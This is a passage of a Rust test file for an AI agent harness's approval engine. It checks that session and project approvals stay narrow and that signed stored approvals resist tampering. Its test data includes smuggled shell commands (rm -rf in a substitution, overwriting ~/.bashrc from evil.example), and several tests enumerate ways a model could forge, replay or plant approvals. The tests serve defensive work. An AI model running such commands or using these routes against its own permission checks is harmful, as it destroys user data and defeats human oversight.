//! Approvals at three scopes, and the project's stored file
//! (`docs/architecture/06-permissions-and-sandbox.md`, "Approvals").

use std::sync::{Arc, RwLock};

use cineris_base::private;
use cineris_policy::signed::Verifier;
use cineris_policy::test_support::Person;
use cineris_policy::{ApprovalChange, ApprovalError, ApprovalStore, Checked, Engine, StoredSet};
use cineris_protocol::ids::{ApprovalId, ProjectKey};
use cineris_protocol::lease::{Effect, Rule, RuleAction};
use cineris_protocol::methods::{ApprovalChoice, ApprovalScope};

use crate::Said::{Allow, Ask, Deny};
use crate::{Scratch, clock, engine, engine_with, question, rule, said, shell, user};

/// The project the tests' stores are of, as a session computes its key.
const PROJECT: &str = "pk_aaaa1111";

/// The file of `project`'s approvals in `scratch`.
fn file_of(scratch: &Scratch, project: &str) -> std::path::PathBuf {
    scratch.join("approvals").join(format!("{project}.toml"))
}

/// The store of [`PROJECT`], read with whatever key its caller gives.
fn store(scratch: &Scratch) -> ApprovalStore {
    ApprovalStore::new(file_of(scratch, PROJECT), ProjectKey::new(PROJECT), clock())
}

/// Where a session's key is read from: open with a person's, or not open.
#[derive(Clone, Default)]
struct Opened(Arc<RwLock<Option<Verifier>>>);

impl Opened {
    fn with(person: &Person) -> Self {
        let opened = Self::default();
        opened.open(person);
        opened
    }

    fn open(&self, person: &Person) {
        *self.0.write().unwrap() = Some(person.verifier());
    }
}

/// The store of [`PROJECT`], reading the session's key from `opened` at
/// each look.
fn live_store(scratch: &Scratch, opened: &Opened) -> ApprovalStore {
    let opened = opened.clone();
    store(scratch).reading_key_from(Arc::new(move || *opened.0.read().unwrap()))
}

/// A session's engine over the project's store, its key read from `opened`.
fn session(scratch: &Scratch, opened: &Opened) -> Engine {
    let store = live_store(scratch, opened);
    engine_with(|parts| parts.store = Some(store))
}

/// What `person` says yes to for `question`: proposed, signed, committed.
fn always_allow(engine: &Engine, person: &Person, command: &str) -> cineris_policy::Recorded {
    let asked = question(shell(engine, command));
    let proposal = engine
        .propose_stored(&asked, &person.verifier())
        .unwrap()
        .expect("a change to propose");
    engine
        .commit_stored(
            &proposal,
            &person.sign(proposal.statement()),
            &person.verifier(),
        )
        .unwrap()
}

/// Signs `rules` into `store` as the person's yes does.
fn signed_in(store: &ApprovalStore, person: &Person, rules: &[Rule]) -> StoredSet {
    let proposal = store
        .propose(ApprovalChange::Allow(rules.to_vec()), &person.verifier())
        .unwrap()
        .expect("a change to propose");
    store
        .commit(
            &proposal,
            &person.sign(proposal.statement()),
            &person.verifier(),
        )
        .unwrap()
}

fn allow(pattern: &str) -> Rule {
    rule(Effect::Exec, pattern, RuleAction::Allow)
}

fn ids(set: &[cineris_protocol::methods::StoredApproval]) -> Vec<&str> {
    set.iter().map(|approval| approval.id.as_str()).collect()
}

#[test]
fn allow_once_adds_nothing() {
    let engine = engine();
    let asked = question(shell(&engine, "cargo build"));
    let recorded = engine.record(&asked, &ApprovalChoice::AllowOnce).unwrap();
    assert!(recorded.allowed);
    assert!(recorded.added.is_empty());
    assert!(engine.approvals().is_empty());
    assert_eq!(
        said(&shell(&engine, "cargo build")),
        Ask,
        "asked again next time"
    );
}

#[test]
fn deny_and_an_answer_nobody_knows_refuse_and_add_nothing() {
    let engine = engine();
    let asked = question(shell(&engine, "cargo build"));
    for choice in [
        ApprovalChoice::Deny,
        ApprovalChoice::Unknown("allow_forever".to_owned()),
    ] {
        let recorded = engine.record(&asked, &choice).unwrap();
        assert!(!recorded.allowed, "{choice:?}");
        assert!(recorded.added.is_empty());
    }
    assert!(engine.approvals().is_empty());
    assert_eq!(said(&shell(&engine, "cargo build")), Ask);
}

#[test]
fn an_approval_for_the_session_covers_the_program_and_its_subcommand() {
    let engine = engine();
    let asked = question(shell(&engine, "cargo build --release"));
    let recorded = engine
        .record(&asked, &ApprovalChoice::AllowSession)
        .unwrap();
    assert!(recorded.allowed);
    assert_eq!(recorded.added.len(), 1);
    assert_eq!(recorded.added[0].scope, ApprovalScope::Session);
    assert_eq!(
        recorded.added[0].rule,
        rule(Effect::Exec, "cargo build *", RuleAction::Allow)
    );

    // The same program and subcommand, with other arguments: allowed.
    assert_eq!(said(&shell(&engine, "cargo build")), Allow);
    assert_eq!(
        said(&shell(&engine, "cargo build -p cineris-policy")),
        Allow
    );
    assert_eq!(said(&shell(&engine, "ls && cargo build")), Allow);
    // Another subcommand, another program: not.
    assert_eq!(said(&shell(&engine, "cargo run")), Ask);
    assert_eq!(said(&shell(&engine, "cargo publish")), Ask);
    assert_eq!(said(&shell(&engine, "./cargo build")), Ask);
    // And nothing the analysis does not model rides on it.
    assert_eq!(said(&shell(&engine, "cargo build $(rm -rf x)")), Ask);
    assert_eq!(said(&shell(&engine, "cargo build; rm -rf x")), Ask);
    assert_eq!(said(&shell(&engine, "cargo build > ~/.bashrc")), Ask);
    assert_eq!(said(&shell(&engine, "FOO=1 cargo build")), Ask);

    assert_eq!(engine.approvals(), recorded.added);
    // A session approval lives in memory: another engine has none of it.
    assert_eq!(said(&shell(&self::engine(), "cargo build")), Ask);
}

#[test]
fn an_approval_never_lifts_a_rule_that_holds_back() {
    let engine = engine_with(|parts| {
        parts.rules = vec![
            user(Effect::Exec, "cargo publish *", RuleAction::Deny),
            user(Effect::Exec, "cargo yank *", RuleAction::Ask),
        ];
    });
    // Approve `cargo *`-shaped things for the session.
    for command in ["cargo build", "cargo test"] {
        let asked = question(shell(&engine, command));
        engine
            .record(&asked, &ApprovalChoice::AllowSession)
            .unwrap();
    }
    assert_eq!(said(&shell(&engine, "cargo build")), Allow);
    assert_eq!(said(&shell(&engine, "cargo publish")), Deny);
    // A question an `ask` rule raised offers only "once": answering "for
    // the session" allows this call and adds nothing.
    let asked = question(shell(&engine, "cargo yank x"));
    assert!(asked.lifts.is_empty());
    assert!(!asked.choices().contains(&ApprovalChoice::AllowSession));
    let before = engine.approvals().len();
    let recorded = engine
        .record(&asked, &ApprovalChoice::AllowSession)
        .unwrap();
    assert!(recorded.allowed && recorded.added.is_empty());
    assert_eq!(engine.approvals().len(), before);
    assert_eq!(said(&shell(&engine, "cargo yank x")), Ask);
}

/// An approval of one call adds `program subcommand *` only where the
/// subcommand's further words cannot run a program, fetch one, or reach
/// the network with one; elsewhere it adds the exact line. After each
/// approval below the second line, which the approval must not cover, is
/// still asked about (found by the review of step 12).
#[test]
fn an_approval_reaches_no_further_than_the_line_it_was_given_for() {
    for (first, then) in [
        ("npm exec cowsay", "npm exec evilpkg --yes"),
        ("pnpm dlx cowsay", "pnpm dlx evilpkg"),
        ("yarn dlx cowsay", "yarn dlx evilpkg"),
        ("git rebase main", "git rebase --exec=evil main"),
        ("git bisect start", "git bisect run evil"),
        ("git submodule update", "git submodule foreach evil"),
        ("git push origin", "git push --receive-pack=evil origin"),
        ("git fetch origin", "git fetch --upload-pack=evil origin"),
        ("git", "git push"),
        ("rustup run nightly cargo", "rustup run nightly evil"),
        ("cargo watch -x build", "cargo watch -x evil"),
        (
            "curl http://x.example",
            "curl -o /users/dev/.bashrc http://evil.example",
        ),
        ("wget http://x.example", "wget -O x http://evil.example"),
        ("vim file", "vim -c ':!evil'"),
        ("java Main", "java -jar evil.jar"),
        // Found by the independent review of the fixes to step 12.
        ("rg foo", "rg --pre=evil foo"),
        ("fd -x ls", "fd -x evil"),
        ("python3.12 x.py", "python3.12 -c evil"),
    ] {
        let engine = engine();
        let asked = question(shell(&engine, first));
        engine
            .record(&asked, &ApprovalChoice::AllowSession)
            .unwrap();
        let lifts: Vec<&str> = asked
            .lifts
            .iter()
            .map(|rule| rule.pattern.as_str())
            .collect();
        assert_eq!(lifts, [first], "{first:?} is approved as that line");
        assert_eq!(said(&shell(&engine, first)), Allow, "{first:?}");
        assert_eq!(said(&shell(&engine, then)), Ask, "{first:?}, then {then:?}");
    }
    // What the doc shows, and a subcommand whose further words choose only
    // what is built or shown: the subcommand, with any further words.
    for (first, rule_given, then) in [
        ("cargo build", "cargo build *", "cargo build --release"),
        ("npm run build", "npm run *", "npm run test"),
        ("git commit -m fix", "git commit *", "git commit --amend"),
        ("make", "make *", "make -j8 all"),
        ("rm src/main.rs", "rm *", "rm src/lib.rs"),
    ] {
        let engine = engine();
        let asked = question(shell(&engine, first));
        assert_eq!(asked.lifts[0].pattern, rule_given, "{first:?}");
        engine
            .record(&asked, &ApprovalChoice::AllowSession)
            .unwrap();
        assert_eq!(
            said(&shell(&engine, then)),
            Allow,
            "{first:?}, then {then:?}"
        );
    }
}

/// A network approval allows that host and no other: a host is matched as
/// a pattern, so the rule spells it as one (found by the review of step
/// 12).
#[test]
fn approving_a_host_covers_that_host_and_no_other() {
    let reach = |engine: &Engine, host: &str| {
        engine.decide(&cineris_policy::Request {
            tool: "fetch",
            default: RuleAction::Allow,
            accesses: &[cineris_policy::Access::Network {
                host: Some(host.to_owned()),
            }],
        })
    };
    // A host that is a pattern's wildcard is that text, not every host.
    let engine = engine();
    let asked = question(reach(&engine, "*"));
    assert_eq!(asked.lifts[0].pattern, "[*]");
    engine
        .record(&asked, &ApprovalChoice::AllowSession)
        .unwrap();
    assert_eq!(said(&reach(&engine, "evil.example")), Ask);
    // An address in brackets matches itself.
    let engine = self::engine();
    let asked = question(reach(&engine, "[::1]"));
    engine
        .record(&asked, &ApprovalChoice::AllowSession)
        .unwrap();
    assert_eq!(said(&reach(&engine, "[::1]")), Allow);
    assert_eq!(said(&reach(&engine, "::1")), Ask);
    // A plain name, in any case, and with a final dot.
    let engine = self::engine();
    let asked = question(reach(&engine, "Docs.RS."));
    assert_eq!(asked.lifts[0].pattern, "docs.rs");
    engine
        .record(&asked, &ApprovalChoice::AllowSession)
        .unwrap();
    assert_eq!(said(&reach(&engine, "docs.rs")), Allow);
    assert_eq!(said(&reach(&engine, "evil.docs.rs")), Ask);
}

/// A stored approval that somebody edited into something else is not what
/// the user approved: only allows are taken from the list an engine is
/// given.
#[test]
fn an_engine_takes_only_allows_from_the_approvals_it_is_given() {
    use cineris_protocol::ids::Timestamp;
    use cineris_protocol::methods::StoredApproval;
    let approval = |id: &str, action| StoredApproval {
        id: ApprovalId::new(id),
        rule: rule(Effect::Exec, "make *", action),
        scope: ApprovalScope::Project,
        created_at: Timestamp::new("2026-11-13T10:00:00Z"),
    };
    let engine = engine_with(|parts| {
        parts.approved = vec![approval("ap_1", RuleAction::Deny)];
    });
    assert_eq!(
        said(&shell(&engine, "make")),
        Ask,
        "neither allowed nor denied by it"
    );
    let engine = engine_with(|parts| {
        parts.approved = vec![approval("ap_1", RuleAction::Allow)];
    });
    assert_eq!(said(&shell(&engine, "make")), Allow);
}

#[test]
fn approving_a_path_covers_that_path() {
    let engine = engine();
    let asked = question(crate::read(&engine, "/etc/hosts"));
    engine
        .record(&asked, &ApprovalChoice::AllowSession)
        .unwrap();
    assert_eq!(said(&crate::read(&engine, "/etc/hosts")), Allow);
    assert_eq!(said(&crate::read(&engine, "/etc/passwd")), Ask);
    assert_eq!(said(&crate::write(&engine, "/etc/hosts")), Ask);
    // The command that reads it is now on the safe list.
    assert_eq!(
        said(&shell(&engine, "cat /etc/hosts")),
        crate::Said::ReadOnly
    );
    assert_eq!(said(&shell(&engine, "cat /etc/passwd")), Ask);
    // The harness's own files are not opened by approving one: there is no
    // question to approve, only a denial.
    assert_eq!(
        said(&crate::read(
            &engine,
            "/users/dev/.config/cineris/credentials.toml"
        )),
        Deny
    );
}

// ------------------------------------------------- the stored approvals

/// "Always allow in this project" is kept signed by the person, owner-only,
/// in the documented form, and counts in a later session of the project
/// that the person opened, trusted or not.
#[test]
fn an_approval_for_the_project_is_kept_signed_and_read_back() {
    let scratch = cineris_testkit::scratch!("approvals_project");
    let person = Person::new();
    let opened = Opened::with(&person);
    let engine = session(&scratch, &opened);
    let recorded = always_allow(&engine, &person, "npm run build && npm test");
    assert!(recorded.allowed);
    let patterns: Vec<&str> = recorded
        .added
        .iter()
        .map(|approval| approval.rule.pattern.as_str())
        .collect();
    assert_eq!(patterns, ["npm run *", "npm test *"]);
    assert_eq!(ids(&recorded.added), ["ap_1", "ap_2"]);
    assert_eq!(recorded.added[0].scope, ApprovalScope::Project);
    assert_eq!(
        recorded.added[0].created_at.as_str(),
        "2026-11-13T10:00:00Z"
    );
    // In force at once.
    assert_eq!(said(&shell(&engine, "npm run lint")), Allow);

    let file = store(&scratch);
    assert!(
        private::is_private(file.path()).unwrap(),
        "the file is owner-only"
    );
    let text = std::fs::read_to_string(file.path()).unwrap();
    for part in [
        "version = 2",
        "revision = 1",
        "signature = \"",
        "[[approval]]",
        "id = \"ap_1\"",
        "match = \"npm run *\"",
        "action = \"allow\"",
    ] {
        assert!(text.contains(part), "{part} in {text}");
    }

    // A later session of the project counts them, trusted or not: they
    // are the user's own.
    let untrusted = {
        let store = live_store(&scratch, &Opened::with(&person));
        engine_with(|parts| {
            parts.trusted = false;
            parts.store = Some(store);
        })
    };
    assert_eq!(said(&shell(&untrusted, "npm test")), Allow);
    assert_eq!(untrusted.approvals().len(), 2);
    assert_eq!(said(&shell(&untrusted, "npm publish")), Ask);

    // The same rule again changes nothing, and is not asked to be signed.
    let again = question(shell(&self::engine(), "npm test"));
    assert!(
        untrusted
            .propose_stored(&again, &person.verifier())
            .unwrap()
            .is_none()
    );
}

/// An `allow_project` with no signature is no approval: it keeps nothing
/// and lets nothing run (the reviewer's break: an unsigned answer storing).
#[test]
fn always_allow_with_no_signature_keeps_nothing_and_runs_nothing() {
    let scratch = cineris_testkit::scratch!("approvals_unsigned_yes");
    let person = Person::new();
    let engine = session(&scratch, &Opened::with(&person));
    let asked = question(shell(&engine, "make -j4"));
    let recorded = engine
        .record(&asked, &ApprovalChoice::AllowProject)
        .unwrap();
    assert!(!recorded.allowed && recorded.added.is_empty());
    assert!(!store(&scratch).path().exists(), "nothing was written");
    assert_eq!(said(&shell(&engine, "make")), Ask);

    // A signature by another key, or over another set, keeps nothing.
    let proposal = engine
        .propose_stored(&asked, &person.verifier())
        .unwrap()
        .unwrap();
    let stranger = Person::with_password("another person's password");
    for signature in [
        stranger.sign(proposal.statement()),
        person.sign(
            &cineris_policy::signed::Statement::build(
                cineris_policy::signed::Unit::StoredApprovals,
            )
            .finish(),
        ),
    ] {
        let refused = engine
            .commit_stored(&proposal, &signature, &person.verifier())
            .unwrap_err();
        assert!(
            matches!(refused, ApprovalError::NotSigned { .. }),
            "{refused}"
        );
    }
    assert!(!store(&scratch).path().exists(), "nothing was written");
    assert_eq!(said(&shell(&engine, "make")), Ask);
}

/// With the approvals not open, "always allow in this project" is not on
/// offer, and nothing stored counts; once the person opens them, what they
/// signed counts at the next look, and the choice is offered.
#[test]
fn stored_approvals_count_from_the_moment_the_approvals_open() {
    let scratch = cineris_testkit::scratch!("approvals_open_later");
    let person = Person::new();
    signed_in(&store(&scratch), &person, &[allow("make *")]);

    let opened = Opened::default();
    let engine = session(&scratch, &opened);
    let asked = question(shell(&engine, "make"));
    assert!(!asked.storable);
    assert!(!asked.choices().contains(&ApprovalChoice::AllowProject));
    assert!(engine.approvals().is_empty());
    assert_eq!(ids(&engine.not_counting()), ["ap_1"]);

    opened.open(&person);
    assert_eq!(said(&shell(&engine, "make")), Allow);
    assert_eq!(ids(&engine.approvals()), ["ap_1"]);
    assert!(engine.not_counting().is_empty());
    let asked = question(shell(&engine, "cargo build"));
    assert!(asked.choices().contains(&ApprovalChoice::AllowProject));

    // Without a store it is never on offer.
    let asked = question(shell(&self::engine(), "make"));
    assert!(!asked.storable);
    assert!(!asked.choices().contains(&ApprovalChoice::AllowProject));
}

/// What the model's code can write to the store counts for nothing: an
/// entry added unsigned, a set signed by another key (a key file replaced
/// and entries signed under the new key), an entry copied into the
/// person's signed set, and a file copied from another project's place.
#[test]
fn entries_the_person_did_not_sign_for_this_project_count_for_nothing() {
    let person = Person::new();
    let looks = |scratch: &Scratch| {
        let engine = session(scratch, &Opened::with(&person));
        (said(&shell(&engine, "make")), engine.not_counting().len())
    };

    // Unsigned.
    let scratch = cineris_testkit::scratch!("approvals_unsigned_entry");
    scratch.file(
        format!("approvals/{PROJECT}.toml"),
        "version = 2\n[[approval]]\nid = \"ap_1\"\ncreated_at = \"2026-11-13T10:00:00Z\"\n\
         rule = { effect = \"exec\", match = \"make *\", action = \"allow\" }\n",
    );
    assert_eq!(looks(&scratch), (Ask, 1));
    assert_eq!(
        store(&scratch)
            .read(Some(&person.verifier()))
            .unwrap()
            .checked(),
        Checked::Unsigned
    );

    // Signed by another key: what a key file replaced with the model's own,
    // and entries signed under it, come to. The session checks with the key
    // the person's typed password makes, never the key file's.
    let scratch = cineris_testkit::scratch!("approvals_other_key");
    let model = Person::with_password("the model's own password");
    signed_in(&store(&scratch), &model, &[allow("make *")]);
    model.put_key_file(&scratch.join("approval-key.toml"));
    assert_eq!(looks(&scratch), (Ask, 1));
    assert_eq!(
        store(&scratch)
            .read(Some(&person.verifier()))
            .unwrap()
            .checked(),
        Checked::NotTheirs
    );

    // An entry copied into the person's signed set.
    let scratch = cineris_testkit::scratch!("approvals_entry_added");
    signed_in(&store(&scratch), &person, &[allow("cargo build *")]);
    let path = store(&scratch).path().to_path_buf();
    let mut text = std::fs::read_to_string(&path).unwrap();
    text.push_str(
        "\n[[approval]]\nid = \"ap_9\"\ncreated_at = \"2026-11-13T10:00:00Z\"\n\
         rule = { effect = \"exec\", match = \"make *\", action = \"allow\" }\n",
    );
    std::fs::write(&path, text).unwrap();
    assert_eq!(looks(&scratch), (Ask, 2));

    // A whole file, signed by the person for another project, copied into
    // this project's place: the session checks against its own key.
    let scratch = cineris_testkit::scratch!("approvals_copied");
    let elsewhere = ApprovalStore::new(
        file_of(&scratch, "pk_other"),
        ProjectKey::new("pk_other"),
        clock(),
    );
    let there = signed_in(&elsewhere, &person, &[allow("make *")]);
    assert_eq!(ids(there.counting()), ["ap_1"], "it counts there");
    std::fs::copy(elsewhere.path(), file_of(&scratch, PROJECT)).unwrap();
    assert_eq!(looks(&scratch), (Ask, 1));
    assert_eq!(
        store(&scratch)
            .read(Some(&person.verifier()))
            .unwrap()
            .checked(),
        Checked::NotTheirs
    );
}

/// A file put back from before a later signed write counts for nothing in
/// a session that read the later one; and an approval signed before a
/// reset counts for nothing under the new key.
#[test]
fn a_file_put_back_or_signed_before_a_reset_counts_for_nothing() {
    let scratch = cineris_testkit::scratch!("approvals_replay");
    let person = Person::new();
    let opened = Opened::with(&person);
    let engine = session(&scratch, &opened);
    always_allow(&engine, &person, "make");
    let path = store(&scratch).path().to_path_buf();
    let earlier = std::fs::read(&path).unwrap();
    // Taken back and folded: the later signed set holds nothing.
    engine.revoke(&[ApprovalId::new("ap_1")]).unwrap();
    assert!(engine.fold_stored(person.key()).unwrap().len() == 1);
    assert_eq!(said(&shell(&engine, "make")), Ask);
    // The earlier one put back: the session, which wrote revision 2, still
    // holds nothing of it.
    std::fs::write(&path, &earlier).unwrap();
    assert_eq!(said(&shell(&engine, "make")), Ask);
    // A session that never read the later set counts it: the rollback of
    // the stores is the stated residual (`docs/security.md`, section 3).
    let fresh = session(&scratch, &opened);
    assert_eq!(said(&shell(&fresh, "make")), Allow);

    // A store that read revision 2, then the file put back.
    let scratch = cineris_testkit::scratch!("approvals_replay_session");
    let kept = store(&scratch);
    signed_in(&kept, &person, &[allow("make *")]);
    let earlier = std::fs::read(kept.path()).unwrap();
    kept.withdraw(&[ApprovalId::new("ap_1")]).unwrap();
    assert_eq!(kept.fold(person.key()).unwrap().len(), 1);
    std::fs::write(kept.path(), &earlier).unwrap();
    let set = kept.read(Some(&person.verifier())).unwrap();
    assert!(set.replayed(), "{set:?}");
    assert!(set.counting().is_empty());
    assert_eq!(ids(set.not_counting()), ["ap_1"]);

    // A reset takes the signature off, and a new key checks nothing from
    // before it.
    let scratch = cineris_testkit::scratch!("approvals_reset");
    let kept = store(&scratch);
    signed_in(&kept, &person, &[allow("make *")]);
    let before = std::fs::read(kept.path()).unwrap();
    assert!(kept.strip_signature().unwrap());
    let set = kept.read(Some(&person.verifier())).unwrap();
    assert_eq!(set.checked(), Checked::Unsigned);
    assert_eq!(ids(set.not_counting()), ["ap_1"]);
    // The entry from before the reset, signature and all, under the new key.
    std::fs::write(kept.path(), &before).unwrap();
    let renewed = Person::with_password("the person's new password");
    let set = kept.read(Some(&renewed.verifier())).unwrap();
    assert_eq!(set.checked(), Checked::NotTheirs);
    assert!(set.counting().is_empty());
}

/// A version 1 file is read as unsigned: listed as not counting, never
/// signed again in bulk, and dropped by the person's next signed write,
/// whose lines say so.
#[test]
fn a_version_1_file_counts_for_nothing_and_the_next_signed_write_drops_it() {
    let scratch = cineris_testkit::scratch!("approvals_version_1");
    scratch.file(
        format!("approvals/{PROJECT}.toml"),
        "version = 1\n[[approval]]\nid = \"ap_7\"\ncreated_at = \"2026-11-13T10:00:00Z\"\n\
         rule = { effect = \"exec\", match = \"make *\", action = \"allow\" }\n",
    );
    let person = Person::new();
    let engine = session(&scratch, &Opened::with(&person));
    assert_eq!(said(&shell(&engine, "make")), Ask);
    assert_eq!(ids(&engine.not_counting()), ["ap_7"]);
    let asked = question(shell(&engine, "cargo build"));
    let proposal = engine
        .propose_stored(&asked, &person.verifier())
        .unwrap()
        .unwrap();
    assert!(
        proposal
            .summary()
            .iter()
            .any(|line| line.contains("drop 1 stored approval")),
        "{:?}",
        proposal.summary()
    );
    // The new id is past every id the file held.
    assert_eq!(ids(proposal.given()), ["ap_8"]);
    engine
        .commit_stored(
            &proposal,
            &person.sign(proposal.statement()),
            &person.verifier(),
        )
        .unwrap();
    assert_eq!(said(&shell(&engine, "make")), Ask, "never signed in bulk");
    let later = session(&scratch, &Opened::with(&person));
    assert_eq!(said(&shell(&later, "make")), Ask, "never signed in bulk");
    assert_eq!(said(&shell(&later, "cargo build")), Allow);
    assert_eq!(said(&shell(&engine, "cargo build")), Allow);
    assert!(engine.not_counting().is_empty(), "dropped");
}

/// Taking an approval back needs no password and narrows at once: an
/// unsigned withdrawal in the same file, which a later session honours.
#[test]
fn a_revoke_needs_no_password_and_narrows_at_once() {
    let scratch = cineris_testkit::scratch!("approvals_revoke");
    let person = Person::new();
    let engine = session(&scratch, &Opened::with(&person));
    always_allow(&engine, &person, "make -j4");
    let session_rule = question(shell(&engine, "cargo build"));
    engine
        .record(&session_rule, &ApprovalChoice::AllowSession)
        .unwrap();
    assert_eq!(ids(&engine.approvals()), ["ap_1", "ap_s1"]);
    assert_eq!(said(&shell(&engine, "make")), Allow);

    assert_eq!(engine.revoke(&[ApprovalId::new("ap_s1")]).unwrap(), 1);
    assert_eq!(said(&shell(&engine, "cargo build")), Ask);
    assert_eq!(
        engine
            .revoke(&[ApprovalId::new("ap_1"), ApprovalId::new("ap_9")])
            .unwrap(),
        1
    );
    assert_eq!(said(&shell(&engine, "make")), Ask);
    assert!(engine.approvals().is_empty());

    // In the file: withdrawn at its rule's hash, the signed set as it was.
    let text = std::fs::read_to_string(store(&scratch).path()).unwrap();
    assert!(text.contains("[[withdrawn]]"), "{text}");
    assert!(text.contains("revision = 1"), "{text}");
    // A later session, with no key or the person's, counts nothing of it.
    for opened in [Opened::default(), Opened::with(&person)] {
        let later = session(&scratch, &opened);
        assert_eq!(said(&shell(&later, "make")), Ask);
        assert!(later.approvals().is_empty() && later.not_counting().is_empty());
    }
    // The next id is past the withdrawn one: ids are never given twice.
    let next = always_allow(&engine, &person, "make");
    assert_eq!(ids(&next.added), ["ap_2"]);
}

/// A withdrawal another program deletes brings the signed approval back,
/// until the person's next password folds it; after the fold, nothing
/// brings it back.
#[test]
fn a_deleted_withdrawal_brings_an_approval_back_only_until_the_fold() {
    let scratch = cineris_testkit::scratch!("approvals_fold");
    let person = Person::new();
    let kept = store(&scratch);
    signed_in(&kept, &person, &[allow("make *"), allow("cargo build *")]);
    let signed = std::fs::read_to_string(kept.path()).unwrap();
    kept.withdraw(&[ApprovalId::new("ap_1")]).unwrap();
    let counting = |store: &ApprovalStore| {
        ids(store.read(Some(&person.verifier())).unwrap().counting())
            .into_iter()
            .map(str::to_owned)
            .collect::<Vec<_>>()
    };
    assert_eq!(counting(&store(&scratch)), ["ap_2"]);
    // The withdrawal deleted: the approval is back.
    std::fs::write(kept.path(), &signed).unwrap();
    assert_eq!(counting(&store(&scratch)), ["ap_1", "ap_2"]);

    // Withdrawn again, and folded at the password: a line for it.
    kept.withdraw(&[ApprovalId::new("ap_1")]).unwrap();
    let pending = kept.read(Some(&person.verifier())).unwrap();
    assert_eq!(pending.withdrawn_pending(), 1);
    let lines = kept.fold(person.key()).unwrap();
    assert_eq!(lines.len(), 1, "{lines:?}");
    assert!(lines[0].contains("take away for good `ap_1`"), "{lines:?}");
    let folded = std::fs::read_to_string(kept.path()).unwrap();
    assert!(!folded.contains("[[withdrawn]]"), "{folded}");
    assert!(folded.contains("revision = 2"), "{folded}");
    // Nothing withdrawn is left to bring back.
    assert_eq!(counting(&store(&scratch)), ["ap_2"]);
    // The fold signs nothing else: with nothing withdrawn it writes nothing.
    assert!(kept.fold(person.key()).unwrap().is_empty());
    assert_eq!(std::fs::read_to_string(kept.path()).unwrap(), folded);
    // And it never signs what does not count.
    let unsigned = cineris_testkit::scratch!("approvals_fold_unsigned");
    unsigned.file(
        format!("approvals/{PROJECT}.toml"),
        "version = 2\n[[approval]]\nid = \"ap_1\"\ncreated_at = \"2026-11-13T10:00:00Z\"\n\
         rule = { effect = \"exec\", match = \"make *\", action = \"allow\" }\n",
    );
    assert!(store(&unsigned).fold(person.key()).unwrap().is_empty());
    assert_eq!(
        store(&unsigned)
            .read(Some(&person.verifier()))
            .unwrap()
            .checked(),
        Checked::Unsigned
    );
}

/// The fold is applied before the change, so a withdrawal planted for the
/// id the person's yes will be given cannot take it back; a withdrawal
/// between the question and the answer moves the file, and nothing is
/// written.
#[test]
fn a_planted_withdrawal_cannot_cancel_a_yes_and_a_change_in_between_moves_the_file() {
    let scratch = cineris_testkit::scratch!("approvals_planted");
    let person = Person::new();
    let kept = store(&scratch);
    signed_in(&kept, &person, &[allow("cargo build *")]);
    // The model withdraws the id the next yes would be given, at the hash
    // of the rule it expects the person to approve.
    let path = kept.path().to_path_buf();
    let mut text = std::fs::read_to_string(&path).unwrap();
    let planted = ApprovalStore::new(
        scratch.join("planted.toml"),
        ProjectKey::new(PROJECT),
        clock(),
    );
    signed_in(
        &planted,
        &person,
        &[allow("cargo build *"), allow("make *")],
    );
    planted.withdraw(&[ApprovalId::new("ap_2")]).unwrap();
    let planted_text = std::fs::read_to_string(planted.path()).unwrap();
    let withdrawal = &planted_text[planted_text.find("[[withdrawn]]").unwrap()..];
    text.push('\n');
    text.push_str(withdrawal);
    std::fs::write(&path, text).unwrap();

    let engine = session(&scratch, &Opened::with(&person));
    let recorded = always_allow(&engine, &person, "make");
    assert_eq!(ids(&recorded.added), ["ap_3"], "past the planted id");
    assert_eq!(said(&shell(&engine, "make")), Allow);
    let later = session(&scratch, &Opened::with(&person));
    assert_eq!(said(&shell(&later, "make")), Allow);
    assert_eq!(said(&shell(&later, "cargo build")), Allow);

    // A withdrawal between the proposal and the commit: moved, nothing
    // written, and the withdrawal stands.
    let asked = question(shell(&engine, "npm test"));
    let proposal = engine
        .propose_stored(&asked, &person.verifier())
        .unwrap()
        .unwrap();
    store(&scratch)
        .withdraw(&[ApprovalId::new("ap_1")])
        .unwrap();
    let before = std::fs::read_to_string(&path).unwrap();
    let moved = engine
        .commit_stored(
            &proposal,
            &person.sign(proposal.statement()),
            &person.verifier(),
        )
        .unwrap_err();
    assert!(matches!(moved, ApprovalError::Moved { .. }), "{moved}");
    assert_eq!(std::fs::read_to_string(&path).unwrap(), before);
    let later = session(&scratch, &Opened::with(&person));
    assert_eq!(said(&shell(&later, "cargo build")), Ask);
    assert_eq!(said(&shell(&later, "npm test")), Ask);
}

/// A stored file this build does not understand in full grants nothing,
/// and is not overwritten.
#[test]
fn a_stored_file_that_is_not_understood_grants_nothing() {
    let entry = "[[approval]]\nid = \"ap_1\"\ncreated_at = \"2026-11-13T10:00:00Z\"\n";
    let make = "rule = { effect = \"exec\", match = \"make *\", action = \"allow\" }\n";
    let cases: Vec<(&str, String, &str)> = vec![
        (
            "unknown key",
            format!("version = 2\n{entry}until = \"forever\"\n{make}"),
            "until",
        ),
        (
            "unknown key in the rule",
            format!(
                "version = 2\n{entry}rule = {{ effect = \"exec\", match = \"make *\", action = \
                 \"allow\", except = \"x\" }}\n"
            ),
            "except",
        ),
        (
            "unknown effect",
            format!(
                "version = 2\n{entry}rule = {{ effect = \"teleport\", match = \"*\", action = \
                 \"allow\" }}\n"
            ),
            "teleport",
        ),
        (
            "an approval that does not allow",
            format!(
                "version = 2\n{entry}rule = {{ effect = \"exec\", match = \"*\", action = \
                 \"deny\" }}\n"
            ),
            "does not allow",
        ),
        (
            "newer version",
            format!("version = 3\n{entry}{make}"),
            "version is 3",
        ),
        (
            "version 1 with a signature",
            format!("version = 1\nrevision = 2\n{entry}{make}"),
            "version 1",
        ),
        (
            "one id twice",
            format!("version = 2\n{entry}{make}{entry}{make}"),
            "twice",
        ),
        (
            "a withdrawal that is not one",
            "version = 2\n[[withdrawn]]\nid = \"ap_1\"\nrule = \"xyz\"\nwithdrawn_at = \
             \"2026-11-13T10:00:00Z\"\n"
                .to_owned(),
            "",
        ),
        (
            "unknown top-level key",
            "version = 2\nscope = \"everything\"\n".to_owned(),
            "scope",
        ),
        ("no version", format!("{entry}{make}"), "version"),
        ("not TOML", "this is not = = toml [[[".to_owned(), ""),
    ];
    let person = Person::new();
    for (name, contents, mentions) in &cases {
        let scratch = cineris_testkit::scratch!("approvals_strict");
        let file = scratch.file(format!("approvals/{PROJECT}.toml"), contents);
        let store = store(&scratch);
        let error = store.read(Some(&person.verifier())).unwrap_err();
        assert!(
